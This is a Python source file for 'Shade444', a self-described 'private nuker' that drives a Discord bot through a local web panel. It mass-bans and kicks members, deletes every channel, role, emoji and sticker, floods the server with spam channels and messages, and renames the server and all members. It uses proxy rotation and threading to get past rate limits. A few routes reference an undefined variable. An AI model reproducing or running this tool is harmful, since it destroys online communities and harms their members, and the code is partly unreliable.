import threading, webbrowser, discord, random, httpx, json, time, os, sys; from discord.ext import commands;from itertools import cycle
from flask import Flask, render_template, request, jsonify

VERSION = '1.0.0'

# Set console encoding for proper character display
if os.name == 'nt':
    os.system('chcp 65001 > nul')
    os.system('mode con: cols=110 lines=30')

__intents__ = discord.Intents.default()
__intents__.members = True
__proxies__, __client__, __config__, __threads__= cycle(open("proxies.txt", "r").read().splitlines()), commands.Bot(command_prefix="+", help_command=None, intents=__intents__), json.load(open("config.json", "r", encoding="utf-8")), 45
token = __config__["token"]
os.system("cls") if os.name == "nt" else os.system("clear")

Shade444_art = """
                          {}██████  ██░ ██  ▄▄▄      ▓█████▄ ▓█████ 
                        {}▒██    ▒ ▓██░ ██▒▒████▄    ▒██▀ ██▌▓█   ▀ 
                        {}░ ▓██▄   ▒██▀▀██░▒██  ▀█▄  ░██   █▌▒███   
                        {}  ▒   ██▒░▓█ ░██ ░██▄▄▄▄██ ░▓█▄   ▌▒▓█  ▄ 
                        {}▒██████▒▒░▓█▒░██▓ ▓█   ▓██▒░▒████▓ ░▒████▒
                        ▒ ▒▓▒ ▒ ░ ▒ ░░▒░▒ ▒▒   ▓▒█░ ▒▒▓  ▒ ░░ ▒░ ░
                        ░ ░▒  ░ ░ ▒ ░▒░ ░  ▒   ▒▒ ░ ░ ▒  ▒  ░ ░  ░
                        ░  ░  ░   ░  ░░ ░  ░   ▒    ░ ░  ░    ░   
                              ░   ░  ░  ░      ░  ░   ░       ░  ░
                            ░{}             
                               *by team shade. its private nuker.*
                              ═══════════════════════════════════         
                         ═════════════════════════════════════════════
                              {}WEB PANEL MODE - Visit http://localhost:5000{}
""".format("\x1b[38;5;17m", "\x1b[38;5;18m", "\x1b[38;5;19m", "\x1b[38;5;20m", "\x1b[38;5;21m", "\x1b[0m", "\x1b[38;5;21m", "\x1b[0m")

# Flask web server
web_app = Flask(__name__)
web_app.config['TEMPLATES_AUTO_RELOAD'] = True
shade_instance = None


class Shade444:
    def __init__(self):
        self.proxy = "http://" + next(__proxies__) if __config__["proxy"] == True else None
        self.session = httpx.Client(proxy=self.proxy) if self.proxy else httpx.Client()
        self.version = cycle(['v10', 'v9'])
        self.banned = []
        self.kicked = []
        self.channels = []
        self.roles = []
        self.emojis = []
        self.messages = []
        self.nicknames = []
        self.stickers = []

 
    def execute_ban(self, guildid: str, member: str, token: str):
        payload = {
            "delete_message_days": random.randint(0, 7)
        }
        while True:
            response = self.session.put(f"https://discord.com/api/{next(self.version)}/guilds/{guildid}/bans/{member}", headers={"Authorization": f"Bot {token}"}, json=payload)
            if response.status_code in [200, 201, 204]:
                print("{}({}+{}) Banned {}{}".format("\x1b[0m", "\x1b[38;5;21m", "\x1b[0m", "\x1b[38;5;21m", member))
                self.banned.append(member)
                break
            elif "retry_after" in response.text:
                time.sleep(response.json()['retry_after'])
            elif "Missing Permissions" in response.text:
                print("{}({}!{}) Missing Permissions {}{}".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m", "\x1b[38;5;208m", member))
                break
            elif "You are being blocked from accessing our API temporarily due to exceeding our rate limits frequently." in response.text:
                print("{}({}!{}) You're being excluded from discord API {}{}".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m"))
                break
            elif "Max number of bans for non-guild members have been exceeded." in response.text:
                print("{}({}!{}) Max number of bans for non-guild members have been exceeded".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m"))
                break
            else:
                print("{}({}-{}) Failed to ban {}{}".format("\x1b[0m", "\x1b[31m", "\x1b[0m", "\x1b[31m", member))
                break
            
    
    def execute_kick(self, guildid: str, member: str, token: str):
        while True:
            response = self.session.delete(f"https://discord.com/api/{next(self.version)}/guilds/{guildid}/members/{member}", headers={"Authorization": f"Bot {token}"})
            if response.status_code in [200, 201, 204]:
                print("{}({}+{}) Kicked {}{}".format("\x1b[0m", "\x1b[38;5;21m", "\x1b[0m", "\x1b[38;5;21m", member))
                self.kicked.append(member)
                break
            elif "retry_after" in response.text:
                print("{}({}!{}) Ratelimited. Delayed {}{}{}s".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m", "\x1b[38;5;208m", response.json()['retry_after'], "\x1b[0m"))
                time.sleep(float(response.json()['retry_after']))
            elif "Missing Permissions" in response.text:
                print("{}({}!{}) Missing Permissions {}{}".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m", "\x1b[38;5;208m", member))
                break
            elif "You are being blocked from accessing our API temporarily due to exceeding our rate limits frequently." in response.text:
                print("{}({}!{}) You're being excluded from discord API {}{}".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m"))
                break
            else:
                print("{}({}-{}) Failed to kick {}{}".format("\x1b[0m", "\x1b[31m", "\x1b[0m", "\x1b[31m", member))
                break
            
    
    def execute_prune(self, guildid: str, days: int, token: str):
        payload = {
            "days": days
        }
        response = self.session.post(f"https://discord.com/api/v9/guilds/{guildid}/prune", headers={"Authorization": f"Bot {token}"}, json=payload)
        if response.status_code == 200:
            print("{}({}+{}) Pruned {}{}{} members".format("\x1b[0m", "\x1b[38;5;21m", "\x1b[0m", "\x1b[38;5;21m", response.json()['pruned'], "\x1b[0m"))
        elif "Max number of prune requests has been reached. Try again later" in response.text:
            print("{}({}!{}) Max number of prune reached. Try again in {}s".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m", response.json()['retry_after']))
        elif "You are being blocked from accessing our API temporarily due to exceeding our rate limits frequently." in response.text:
            print("{}({}!{}) You're being temporarly excluded from discord API".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m"))
        else:
            print("{}({}-{}) Failed to prune {}{}".format("\x1b[0m", "\x1b[31m", "\x1b[0m", "\x1b[31m", guildid))
            
            
    def execute_crechannels(self, guildid: str, channelsname: str, type: int, token: str):
        payload = {
            "type": type,
            "name": channelsname,
            "permission_overwrites": []
        }
        channelsname = channelsname.replace(" ", "-")
        while True:
            response = self.session.post(f"https://discord.com/api/{next(self.version)}/guilds/{guildid}/channels", headers={"Authorization": f"Bot {token}"}, json=payload)
            if response.status_code == 201:
                print("{}({}+{}) Created {}#{}".format("\x1b[0m", "\x1b[38;5;21m", "\x1b[0m", "\x1b[38;5;21m", channelsname))
                self.channels.append(1)
                break
            elif "retry_after" in response.text:
                print("{}({}!{}) Ratelimited. Delayed {}{}{}s".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m", "\x1b[38;5;208m", response.json()['retry_after'], "\x1b[0m"))
                time.sleep(float(response.json()['retry_after']))
            elif "Missing Permissions" in response.text:
                print("{}({}!{}) Missing Permissions {}#{}".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m", "\x1b[38;5;208m", channelsname))
                break
            elif "You are being blocked from accessing our API temporarily due to exceeding our rate limits frequently." in response.text:
                print("{}({}!{}) You're being temporarly excluded from discord API".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m"))
                break
            else:
                print("{}({}-{}) Failed to create {}#{}".format("\x1b[0m", "\x1b[31m", "\x1b[0m", "\x1b[31m", channelsname))
                break
            
            
    def execute_creroles(self, guildid: str, rolesname: str, token: str):
        colors = random.choice([0x0000FF, 0xFFFFFF, 0xFF0000, 0x00FF00, 0x0000FF, 0xFFFF00, 0x00FFFF, 0xFF00FF, 0xC0C0C0, 0x808080, 0x800000, 0x808000, 0x008000, 0x800080, 0x008080, 0x000080])
        payload = {
            "name": rolesname,
            "color": colors
        }
        while True:
            response = self.session.post(f"https://discord.com/api/{next(self.version)}/guilds/{guildid}/roles", headers={"Authorization": f"Bot {token}"}, json=payload)
            if response.status_code == 200:
                print("{}({}+{}) Created {}@{}".format("\x1b[0m", "\x1b[38;5;21m", "\x1b[0m", "\x1b[38;5;21m", rolesname))
                self.roles.append(1)
                break
            elif "retry_after" in response.text:
                print("{}({}!{}) Ratelimited. Delayed {}{}{}s".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m", "\x1b[38;5;208m", response.json()['retry_after'], "\x1b[0m"))
                time.sleep(float(response.json()['retry_after']))
            elif "Missing Permissions" in response.text:
                print("{}({}!{}) Missing Permissions {}@{}".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m", "\x1b[38;5;208m", rolesname))
                break
            elif "You are being blocked from accessing our API temporarily due to exceeding our rate limits frequently." in response.text:
                print("{}({}!{}) You're being temporarly excluded from discord API".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m"))
                break
            else:
                print("{}({}-{}) Failed to create {}@{}".format("\x1b[0m", "\x1b[31m", "\x1b[0m", "\x1b[31m", rolesname))
                break
            
    
    def execute_delchannels(self, channel: str, token: str):
        while True:
            response = self.session.delete(f"https://discord.com/api/{next(self.version)}/channels/{channel}", headers={"Authorization": f"Bot {token}"})
            if response.status_code == 200:
                print("{}({}+{}) Deleted {}{}".format("\x1b[0m", "\x1b[38;5;21m", "\x1b[0m", "\x1b[38;5;21m", channel))
                self.channels.append(channel)
                break
            elif "retry_after" in response.text:
                print("{}({}!{}) Ratelimited. Delayed {}{}{}s".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m", "\x1b[38;5;208m", response.json()['retry_after'], "\x1b[0m"))
                time.sleep(float(response.json()['retry_after']))
            elif "Missing Permissions" in response.text:
                print("{}({}!{}) Missing Permissions {}{}".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m", "\x1b[38;5;208m", channel))
                break
            elif "You are being blocked from accessing our API temporarily due to exceeding our rate limits frequently." in response.text:
                print("{}({}!{}) You're being temporarly excluded from discord API".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m"))
                break
            else:
                print("{}({}-{}) Failed to delete {}{}".format("\x1b[0m", "\x1b[31m", "\x1b[0m", "\x1b[31m", channel))
                break
            
            
    def execute_delroles(self, guildid: str, role: str, token: str):
        while True:
            response = self.session.delete(f"https://discord.com/api/{next(self.version)}/guilds/{guildid}/roles/{role}", headers={"Authorization": f"Bot {token}"})
            if response.status_code == 204:
                print("{}({}+{}) Deleted {}{}".format("\x1b[0m", "\x1b[38;5;21m", "\x1b[0m", "\x1b[38;5;21m", role))
                self.roles.append(role)
                break
            elif "retry_after" in response.text:
                print("{}({}!{}) Ratelimited. Delayed {}{}{}s".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m", "\x1b[38;5;208m", response.json()['retry_after'], "\x1b[0m"))
                time.sleep(float(response.json()['retry_after']))
            elif "Missing Permissions" in response.text:
                print("{}({}!{}) Missing Permissions {}{}".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m", "\x1b[38;5;208m", role))
                break
            elif "You are being blocked from accessing our API temporarily due to exceeding our rate limits frequently." in response.text:
                print("{}({}!{}) You're being temporarly excluded from discord API".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m"))
                break
            else:
                print("{}({}-{}) Failed to delete {}{}".format("\x1b[0m", "\x1b[31m", "\x1b[0m", "\x1b[31m", role))
                break
            
    def execute_delemojis(self, guildid: str, emoji: str, token: str):
        while True:
            response = self.session.delete(f"https://discord.com/api/{next(self.version)}/guilds/{guildid}/emojis/{emoji}", headers={"Authorization": f"Bot {token}"})
            if response.status_code == 204:
                print("{}({}+{}) Deleted {}{}".format("\x1b[0m", "\x1b[38;5;21m", "\x1b[0m", "\x1b[38;5;21m", emoji))
                self.emojis.append(emoji)
                break
            elif "retry_after" in response.text:
                print("{}({}!{}) Ratelimited. Delayed {}{}{}s".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m", "\x1b[38;5;208m", response.json()['retry_after'], "\x1b[0m"))
                time.sleep(float(response.json()['retry_after']))
            elif "Missing Permissions" in response.text:
                print("{}({}!{}) Missing Permissions {}{}".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m", "\x1b[38;5;208m", emoji))
                break
            elif "You are being blocked from accessing our API temporarily due to exceeding our rate limits frequently." in response.text:
                print("{}({}!{}) You're being temporarly excluded from discord API".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m"))
                break
            else:
                print("{}({}-{}) Failed to delete {}{}".format("\x1b[0m", "\x1b[31m", "\x1b[0m", "\x1b[31m", emoji))
                break
            
    
    def execute_massping(self, channel: str, content: str, token: str):
        while True:
            response = self.session.post(f"https://discord.com/api/{next(self.version)}/channels/{channel}/messages", headers={"Authorization": f"Bot {token}"}, json={"content": content})
            if response.status_code == 200:
                print("{}({}+{}) Spammed {}{}{} in {}{}".format("\x1b[0m", "\x1b[38;5;21m", "\x1b[0m", "\x1b[38;5;21m", content, "\x1b[0m", "\x1b[38;5;21m", channel))
                self.messages.append(channel)
                break
            elif "retry_after" in response.text:
                print("{}({}!{}) Ratelimited. Delayed {}{}{}s".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m", "\x1b[38;5;208m", response.json()['retry_after'], "\x1b[0m"))
                time.sleep(float(response.json()['retry_after']))
            elif "Missing Permissions" in response.text:
                print("{}({}!{}) Missing Permissions {}{}".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m", "\x1b[38;5;208m", channel))
                break
            elif "You are being blocked from accessing our API temporarily due to exceeding our rate limits frequently." in response.text:
                print("{}({}!{}) You're being temporarly excluded from discord API".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m"))
                break
            else:
                print("{}({}-{}) Failed to spam {}{}".format("\x1b[0m", "\x1b[31m", "\x1b[0m", "\x1b[31m", channel))
                break

    
    def execute_nickname_all(self, guildid: str, member: str, nickname: str, token: str):
        payload = {"nick": nickname}
        while True:
            response = self.session.patch(f"https://discord.com/api/{next(self.version)}/guilds/{guildid}/members/{member}", headers={"Authorization": f"Bot {token}"}, json=payload)
            if response.status_code == 200:
                print("{}({}+{}) Changed nickname of {}{}{} to {}{}{}".format("\x1b[0m", "\x1b[38;5;21m", "\x1b[0m", "\x1b[38;5;21m", member, "\x1b[0m", "\x1b[38;5;21m", nickname, "\x1b[0m"))
                self.nicknames.append(member)
                break
            elif "retry_after" in response.text:
                print("{}({}!{}) Ratelimited. Delayed {}{}{}s".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m", "\x1b[38;5;208m", response.json()['retry_after'], "\x1b[0m"))
                time.sleep(float(response.json()['retry_after']))
            elif "Missing Permissions" in response.text:
                print("{}({}!{}) Missing Permissions {}{}".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m", "\x1b[38;5;208m", member))
                break
            elif "You are being blocked from accessing our API temporarily due to exceeding our rate limits frequently." in response.text:
                print("{}({}!{}) You're being temporarly excluded from discord API".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m"))
                break
            else:
                print("{}({}-{}) Failed to change nickname {}{}".format("\x1b[0m", "\x1b[31m", "\x1b[0m", "\x1b[31m", member))
                break
    
    def execute_change_guild_name(self, guildid: str, name: str, token: str):
        payload = {"name": name}
        response = self.session.patch(f"https://discord.com/api/v9/guilds/{guildid}", headers={"Authorization": f"Bot {token}"}, json=payload)
        if response.status_code == 200:
            print("{}({}+{}) Changed guild name to {}{}{}".format("\x1b[0m", "\x1b[38;5;21m", "\x1b[0m", "\x1b[38;5;21m", name, "\x1b[0m"))
        elif "retry_after" in response.text:
            print("{}({}!{}) Ratelimited. Delayed {}{}{}s".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m", "\x1b[38;5;208m", response.json()['retry_after'], "\x1b[0m"))
        elif "Missing Permissions" in response.text:
            print("{}({}!{}) Missing Permissions".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m"))
        else:
            print("{}({}-{}) Failed to change guild name".format("\x1b[0m", "\x1b[31m", "\x1b[0m"))
    
    def execute_delstickers(self, guildid: str, sticker: str, token: str):
        while True:
            response = self.session.delete(f"https://discord.com/api/{next(self.version)}/guilds/{guildid}/stickers/{sticker}", headers={"Authorization": f"Bot {token}"})
            if response.status_code == 204:
                print("{}({}+{}) Deleted {}{}".format("\x1b[0m", "\x1b[38;5;21m", "\x1b[0m", "\x1b[38;5;21m", sticker))
                self.stickers.append(sticker)
                break
            elif "retry_after" in response.text:
                print("{}({}!{}) Ratelimited. Delayed {}{}{}s".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m", "\x1b[38;5;208m", response.json()['retry_after'], "\x1b[0m"))
                time.sleep(float(response.json()['retry_after']))
            elif "Missing Permissions" in response.text:
                print("{}({}!{}) Missing Permissions {}{}".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m", "\x1b[38;5;208m", sticker))
                break
            elif "You are being blocked from accessing our API temporarily due to exceeding our rate limits frequently." in response.text:
                print("{}({}!{}) You're being temporarly excluded from discord API".format("\x1b[0m", "\x1b[38;5;208m", "\x1b[0m"))
                break
            else:
                print("{}({}-{}) Failed to delete {}{}".format("\x1b[0m", "\x1b[31m", "\x1b[0m", "\x1b[31m", sticker))
                break

    
    def execute_nuke_all(self, guildid: str, token: str):
        print("{}({}Shade444{}) Starting NUKE ALL - this will execute all destructive operations!".format("\x1b[0m", "\x1b[38;5;21m", "\x1b[0m"))
        time.sleep(2)
        
        # Delete all channels
        print("{}({}Shade444{}) Deleting all channels...".format("\x1b[0m", "\x1b[38;5;21m", "\x1b[0m"))
        self.channels.clear()
        channels = self.session.get(f"https://discord.com/api/v9/guilds/{guildid}/channels", headers={"Authorization": f"Bot {token}"}).json()
        for channel in channels:
            t = threading.Thread(target=self.execute_delchannels, args=(channel['id'], token))
            t.start()
            while threading.active_count() >= __threads__:
                t.join()
        
        # Delete all roles
        print("{}({}Shade444{}) Deleting all roles...".format("\x1b[0m", "\x1b[38;5;21m", "\x1b[0m"))
        self.roles.clear()
        roles = self.session.get(f"https://discord.com/api/v9/guilds/{guildid}/roles", headers={"Authorization": f"Bot {token}"}).json()
        for role in roles:
            t = threading.Thread(target=self.execute_delroles, args=(guildid, role['id'], token))
            t.start()
            while threading.active_count() >= __threads__:
                t.join()
        
        # Delete all emojis
        print("{}({}Shade444{}) Deleting all emojis...".format("\x1b[0m", "\x1b[38;5;21m", "\x1b[0m"))
        self.emojis.clear()
        emojis = self.session.get(f"https://discord.com/api/v9/guilds/{guildid}/emojis", headers={"Authorization": f"Bot {token}"}).json()
        for emoji in emojis:
            t = threading.Thread(target=self.execute_delemojis, args=(guildid, emoji['id'], token))
            t.start()
            while threading.active_count() >= __threads__:
                t.join()
        
        # Delete all stickers
        print("{}({}Shade444{}) Deleting all stickers...".format("\x1b[0m", "\x1b[38;5;21m", "\x1b[0m"))
        self.stickers.clear()
        stickers = self.session.get(f"https://discord.com/api/v9/guilds/{guildid}/stickers", headers={"Authorization": f"Bot {token}"}).json()
        for sticker in stickers:
            t = threading.Thread(target=self.execute_delstickers, args=(guildid, sticker['id'], token))
            t.start()
            while threading.active_count() >= __threads__:
                t.join()
        
        # Create spam channels
        print("{}({}Shade444{}) Creating spam channels...".format("\x1b[0m", "\x1b[38;5;21m", "\x1b[0m"))
        self.channels.clear()
        for i in range(50):
            t = threading.Thread(target=self.execute_crechannels, args=(guildid, random.choice(__config__["nuke"]["channels_name"]), 0, token))
            t.start()
            while threading.active_count() >= __threads__:
                t.join()
        
        # Spam messages
        print("{}({}Shade444{}) Spamming messages...".format("\x1b[0m", "\x1b[38;5;21m", "\x1b[0m"))
        self.messages.clear()
        channels_list = self.session.get(f"https://discord.com/api/v9/guilds/{guildid}/channels", headers={"Authorization": f"Bot {token}"}).json()
        channel_ids = [ch['id'] for ch in channels_list]
        channelz = cycle(channel_ids)
        for i in range(100):
            t = threading.Thread(target=self.execute_massping, args=(next(channelz), random.choice(__config__["nuke"]["messages_content"]), token))
            t.start()
            while threading.active_count() >= __threads__ - 15:
                t.join()
        
        time.sleep(3)
        print("{}({}Shade444{}) NUKE ALL completed! Server has been destroyed.".format("\x1b[0m", "\x1b[38;5;21m", "\x1b[0m"))
        time.sleep(2)


# Web Panel Routes
@web_app.route('/')
def index():
    return render_template('index.html')

@web_app.route('/api/ban', methods=['POST'])
def api_ban():
    try:
        data = request.json
        guild_id = data.get('guild_id')
        fetch = data.get('fetch', False)
        
        if not guild_id:
            return jsonify({"success": False, "message": "Guild ID not provided"})
        
        if fetch:
            try:
                guild = __client__.get_guild(int(guild_id))
                with open("fetched/members.txt", "w") as a:
                    for member in guild.members:
                        a.write(f"{member.id}\n")
            except: pass
        
        def run_ban():
            shade = Shade444()
            shade.banned.clear()
            members = open("fetched/members.txt", "r").read().splitlines()
            for member in members:
                t = threading.Thread(target=shade.execute_ban, args=(guild_id, member, token))
                t.start()
                while threading.active_count() >= __threads__:
                    t.join()
        
        threading.Thread(target=run_ban, daemon=True).start()
        return jsonify({"success": True, "message": "Ban operation started"})
    except Exception as e:
        return jsonify({"success": False, "message": str(e)})

@web_app.route('/api/kick', methods=['POST'])
def api_kick():
    try:
        data = request.json
        guild_id = data.get('guild_id')
        if not guild_id:
            return jsonify({"success": False, "message": "Guild ID not provided"})
        
        def run_kick():
            shade = Shade444()
            shade.kicked.clear()
            members = open("fetched/members.txt", "r").read().splitlines()
            for member in members:
                t = threading.Thread(target=shade.execute_kick, args=(guild_id, member, token))
                t.start()
                while threading.active_count() >= __threads__:
                    t.join()
        
        threading.Thread(target=run_kick, daemon=True).start()
        return jsonify({"success": True, "message": "Kick operation started"})
    except Exception as e:
        return jsonify({"success": False, "message": str(e)})

@web_app.route('/api/prune', methods=['POST'])
def api_prune():
    try:
        data = request.json
        guild_id = data.get('guild_id')
        days = data.get('days', 7)
        if not guild_id:
            return jsonify({"success": False, "message": "Guild ID not provided"})
        shade = Shade444()
        shade.execute_prune(guild_id, days, token)
        return jsonify({"success": True, "message": f"Prune operation completed for {days} days"})
    except Exception as e:
        return jsonify({"success": False, "message": str(e)})

@web_app.route('/api/create-channels', methods=['POST'])
def api_create_channels():
    try:
        data = request.json
        guild_id = data.get('guild_id')
        channel_type = 2 if data.get('type') == 'voice' else 0
        amount = data.get('amount', 10)
        if not guild_id:
            return jsonify({"success": False, "message": "Guild ID not provided"})
        
        def run_create():
            shade = Shade444()
            shade.channels.clear()
            for i in range(amount):
                t = threading.Thread(target=shade.execute_crechannels, args=(guild_id, random.choice(__config__["nuke"]["channels_name"]), channel_type, token))
                t.start()
                while threading.active_count() >= __threads__:
                    t.join()
        
        threading.Thread(target=run_create, daemon=True).start()
        return jsonify({"success": True, "message": f"Creating {amount} channels"})
    except Exception as e:
        return jsonify({"success": False, "message": str(e)})

@web_app.route('/api/create-roles', methods=['POST'])
def api_create_roles():
    try:
        data = request.json
        guild_id = data.get('guild_id')
        amount = data.get('amount', 10)
        if not guild_id:
            return jsonify({"success": False, "message": "Guild ID not provided"})
        
        def run_create():
            shade = Shade444()
            shade.roles.clear()
            for i in range(amount):
                t = threading.Thread(target=shade.execute_creroles, args=(guild_id, random.choice(__config__["nuke"]["roles_name"]), token))
                t.start()
                while threading.active_count() >= __threads__:
                    t.join()
        
        threading.Thread(target=run_create, daemon=True).start()
        return jsonify({"success": True, "message": f"Creating {amount} roles"})
    except Exception as e:
        return jsonify({"success": False, "message": str(e)})

@web_app.route('/api/delete-channels', methods=['POST'])
def api_delete_channels():
    try:
        data = request.json
        guild_id = data.get('guild_id')
        if not guild_id:
            return jsonify({"success": False, "message": "Guild ID not provided"})
        
        def run_delete():
            shade = Shade444()
            shade.channels.clear()
            channels = shade.session.get(f"https://discord.com/api/v9/guilds/{guild_id}/channels", headers={"Authorization": f"Bot {token}"}).json()
            for channel in channels:
                t = threading.Thread(target=shade.execute_delchannels, args=(channel['id'], token))
                t.start()
                while threading.active_count() >= __threads__:
                    t.join()
        
        threading.Thread(target=run_delete, daemon=True).start()
        return jsonify({"success": True, "message": "Deleting all channels"})
    except Exception as e:
        return jsonify({"success": False, "message": str(e)})

@web_app.route('/api/delete-roles', methods=['POST'])
def api_delete_roles():
    try:
        data = request.json
        guild_id = data.get('guild_id')
        if not guild_id:
            return jsonify({"success": False, "message": "Guild ID not provided"})
        
        def run_delete():
            shade = Shade444()
            shade.roles.clear()
            roles = shade.session.get(f"https://discord.com/api/v9/guilds/{guild_id}/roles", headers={"Authorization": f"Bot {token}"}).json()
            for role in roles:
                t = threading.Thread(target=shade.execute_delroles, args=(guild_id, role['id'], token))
                t.start()
                while threading.active_count() >= __threads__:
                    t.join()
        
        threading.Thread(target=run_delete, daemon=True).start()
        return jsonify({"success": True, "message": "Deleting all roles"})
    except Exception as e:
        return jsonify({"success": False, "message": str(e)})

@web_app.route('/api/delete-emojis', methods=['POST'])
def api_delete_emojis():
    try:
        data = request.json
        guild_id = data.get('guild_id')
        if not guild_id:
            return jsonify({"success": False, "message": "Guild ID not provided"})
        
        def run_delete():
            shade = Shade444()
            shade.emojis.clear()
            emojis = shade.session.get(f"https://discord.com/api/v9/guilds/{guild_id}/emojis", headers={"Authorization": f"Bot {token}"}).json()
            for emoji in emojis:
                t = threading.Thread(target=shade.execute_delemojis, args=(guild_id, emoji['id'], token))
                t.start()
                while threading.active_count() >= __threads__:
                    t.join()
        
        threading.Thread(target=run_delete, daemon=True).start()
        return jsonify({"success": True, "message": "Deleting all emojis"})
    except Exception as e:
        return jsonify({"success": False, "message": str(e)})

@web_app.route('/api/spam', methods=['POST'])
def api_spam():
    try:
        data = request.json
        guild_id = data.get('guild_id')
        amount = data.get('amount', 50)
        if not guild_id:
            return jsonify({"success": False, "message": "Guild ID not provided"})
        
        def run_spam():
            shade = Shade444()
            shade.messages.clear()
            channels_list = shade.session.get(f"https://discord.com/api/v9/guilds/{guild_id}/channels", headers={"Authorization": f"Bot {token}"}).json()
            channel_ids = [ch['id'] for ch in channels_list]
            channelz = cycle(channel_ids)
            for i in range(amount):
                t = threading.Thread(target=shade.execute_massping, args=(next(channelz), random.choice(__config__["nuke"]["messages_content"]), token))
                t.start()
                while threading.active_count() >= __threads__ - 15:
                    t.join()
        
        threading.Thread(target=run_spam, daemon=True).start()
        return jsonify({"success": True, "message": f"Spamming {amount} messages"})
    except Exception as e:
        return jsonify({"success": False, "message": str(e)})

@web_app.route('/api/nickname-all', methods=['POST'])
def api_nickname_all():
    try:
        data = request.json
        guild_id = data.get('guild_id')
        nickname = data.get('nickname', '')
        fetch = data.get('fetch', False)
        if not guild_id:
            return jsonify({"success": False, "message": "Guild ID not provided"})
        
        if fetch:
            try:
                guild = __client__.get_guild(int(guild_id))
                with open("fetched/members.txt", "w") as a:
                    for member in guild.members:
                        a.write(f"{member.id}\n")
            except: pass
        
        def run_nickname():
            shade = Shade444()
            shade.nicknames.clear()
            members = open("fetched/members.txt", "r").read().splitlines()
            for member in members:
                t = threading.Thread(target=shade.execute_nickname_all, args=(guild_id, member, nickname, token))
                t.start()
                while threading.active_count() >= __threads__:
                    t.join()
        
        threading.Thread(target=run_nickname, daemon=True).start()
        return jsonify({"success": True, "message": f"Changing all nicknames to '{nickname}'"})
    except Exception as e:
        return jsonify({"success": False, "message": str(e)})

@web_app.route('/api/change-guild-name', methods=['POST'])
def api_change_guild_name():
    try:
        new_name = __config__["nuke"].get("guild_name", "Nuked by Shade444")
        shade = Shade444()
        shade.execute_change_guild_name(guildid, new_name, token)
        return jsonify({"success": True, "message": f"Guild name changed to '{new_name}'"})
    except Exception as e:
        return jsonify({"success": False, "message": str(e)})

@web_app.route('/api/delete-stickers', methods=['POST'])
def api_delete_stickers():
    try:
        def run_delete():
            shade = Shade444()
            shade.stickers.clear()
            stickers = shade.session.get(f"https://discord.com/api/v9/guilds/{guildid}/stickers", headers={"Authorization": f"Bot {token}"}).json()
            for sticker in stickers:
                t = threading.Thread(target=shade.execute_delstickers, args=(guildid, sticker['id'], token))
                t.start()
                while threading.active_count() >= __threads__:
                    t.join()
        
        threading.Thread(target=run_delete, daemon=True).start()
        return jsonify({"success": True, "message": "Deleting all stickers"})
    except Exception as e:
        return jsonify({"success": False, "message": str(e)})

@web_app.route('/api/nuke-all', methods=['POST'])
def api_nuke_all():
    try:
        def run_nuke():
            shade = Shade444()
            shade.execute_nuke_all(guildid, token)
        
        threading.Thread(target=run_nuke, daemon=True).start()
        return jsonify({"success": True, "message": "NUKE ALL operation started - Server destruction in progress!"})
    except Exception as e:
        return jsonify({"success": False, "message": str(e)})

            
    
@__client__.event
async def on_ready():
    print("{}({}Shade444{}) Authenticated as{}: {}{}".format("\x1b[0m", "\x1b[38;5;21m", "\x1b[0m", "\x1b[38;5;21m", "\x1b[0m", f"{__client__.user.name}#{__client__.user.discriminator}"))
    print("{}({}Shade444{}) Opening Web Panel at http://localhost:5000".format("\x1b[0m", "\x1b[38;5;21m", "\x1b[0m"))
    time.sleep(1)
    webbrowser.open("http://localhost:5000")
    

if __name__ == "__main__":
    try:
        os.system("title Shade444 Nuker ^| Web Panel Mode")
        print(Shade444_art)
        print("{}({}Shade444{}) Starting Web Panel on http://localhost:5000".format("\x1b[0m", "\x1b[38;5;21m", "\x1b[0m"))
        print("{}({}Shade444{}) Configure Guild ID in the web interface".format("\x1b[0m", "\x1b[38;5;21m", "\x1b[0m"))
        
        # Start Flask web server in background
        web_thread = threading.Thread(target=lambda: web_app.run(host='0.0.0.0', port=5000, debug=False, use_reloader=False), daemon=True)
        web_thread.start()
        
        # Start Discord bot
        __client__.run(token)
    except KeyboardInterrupt:
        print("\n{}({}Shade444{}) Shutting down...".format("\x1b[0m", "\x1b[38;5;21m", "\x1b[0m"))
        os._exit(0)
    except Exception as e:
        print("{}({}-{}) {}".format("\x1b[0m", "\x1b[31m", "\x1b[0m", e))
        time.sleep(1.5)
        os._exit(0)
